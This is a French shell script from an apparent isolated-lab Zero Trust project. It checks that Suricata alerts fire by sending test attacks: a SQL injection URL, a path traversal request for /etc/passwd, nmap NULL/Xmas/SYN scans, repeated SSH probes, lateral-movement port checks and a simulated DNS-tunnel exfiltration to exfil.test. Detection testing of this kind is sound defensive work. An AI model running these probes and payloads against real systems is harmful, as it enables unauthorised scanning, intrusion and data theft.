#!/bin/sh
# Projet 6 – Zero Trust · P4 · test rapide de la détection (LABO ISOLÉ UNIQUEMENT)
#
# Envoie une petite attaque par règle importante et dit quel SID doit apparaître.
# Ce n'est PAS la campagne de P6 : juste la preuve que Suricata est bien branché.
# À faire AVANT de démarrer la réponse automatique de P5 (sinon l'Attaquant est mis
# en quarantaine au 1er test et les suivants ne passent plus).
#
#   sh test_detection.sh legitime   sur le CLIENT EXTERNE 192.168.100.20 -> aucune alerte attendue
#   sh test_detection.sh wan        sur l'ATTAQUANT 192.168.100.10       -> 1000004, 1000005, 1000001, 1000008, 1000009, 1000006
#   sh test_detection.sh employe    sur le PC EMPLOYÉ 2 10.0.21.11 (état B) -> 1000003, 1000011, 1000010, 1000018
#
# Ensuite, sur OPNsense :  sh /root/p4/installer_p4.sh etat
#   et :  python3 /root/p4/valider_eve.py /var/log/suricata/eve.json | grep 'alertes par'

WEB=10.0.10.10
FW_WAN=192.168.100.1
MODE="${1:-}"

etape() { printf '\n== %s  (attendu : %s)\n' "$1" "$2"; }
besoin() { command -v "$1" >/dev/null 2>&1 || { echo "outil manquant : $1 (installer : sudo apt install $2)"; exit 1; }; }

case "$MODE" in
legitime)
    besoin curl curl
    etape "N1 : 20 visites du site" "AUCUNE alerte"
    i=0; while [ $i -lt 20 ]; do curl -s -o /dev/null -w '%{http_code} ' "http://$WEB/"; i=$((i+1)); done; echo
    ;;
wan)
    besoin nmap nmap; besoin curl curl; besoin nc netcat-openbsd
    [ "$(id -u)" -eq 0 ] || { echo "lancer avec sudo (nmap -sS/-sN/-sX)"; exit 1; }
    # Ordre voulu : les tests HTTP d'abord (après une quarantaine, plus aucune connexion n'aboutit)
    etape "A6 injection SQL" "1000008 blocked"
    curl -s -m 5 -o /dev/null "http://$WEB/produits.php?id=1%20UNION%20SELECT%201,2" || true; sleep 2
    etape "A6 traversée"  "1000009 blocked"
    curl -s -m 5 -o /dev/null --path-as-is "http://$WEB/../../etc/passwd" || true; sleep 2
    etape "A1 scan NULL"  "1000004 blocked";  nmap -sN -Pn -p 22 "$WEB" >/dev/null; sleep 2
    etape "A1 scan Xmas"  "1000005 blocked";  nmap -sX -Pn -p 23 "$WEB" >/dev/null; sleep 2
    etape "A1 scan SYN"   "1000001 blocked";  nmap -sS -Pn -T4 -p 1-100 "$WEB" >/dev/null; sleep 2
    etape "A5 SSH répété vers le pare-feu" "1000006 allowed"
    i=0; while [ $i -lt 6 ]; do nc -z -w 1 "$FW_WAN" 22 >/dev/null 2>&1; i=$((i+1)); done
    echo; echo "ATTENTION : si la réponse auto de P5 tourne, l'Attaquant est maintenant en QUARANTAINE (normal)."
    ;;
employe)
    besoin nc netcat-openbsd; besoin dig dnsutils
    etape "A4 PC2 -> BD 3306"        "1000003";  nc -z -w 1 10.0.22.50 3306
    etape "A4 PC2 -> poste admin 22" "1000011";  nc -z -w 1 10.0.23.100 22
    etape "A4 ping vers Serveurs"    "1000010";  ping -c 3 -i 0.5 10.0.22.50 >/dev/null
    etape "A3 tunnel DNS (12 requêtes longues)" "1000018"
    i=0; while [ $i -lt 12 ]; do
        L=$(head -c 40 /dev/urandom | od -An -tx1 | tr -d ' \n' | cut -c1-40)
        dig +short +time=1 +tries=1 "$L.exfil.test" @10.0.21.1 >/dev/null 2>&1; i=$((i+1))
    done
    ;;
*)
    sed -n "2,15p" "$0"; exit 1 ;;
esac
echo; echo "Fini. Vérifie sur OPNsense (voir en-tête du script)."
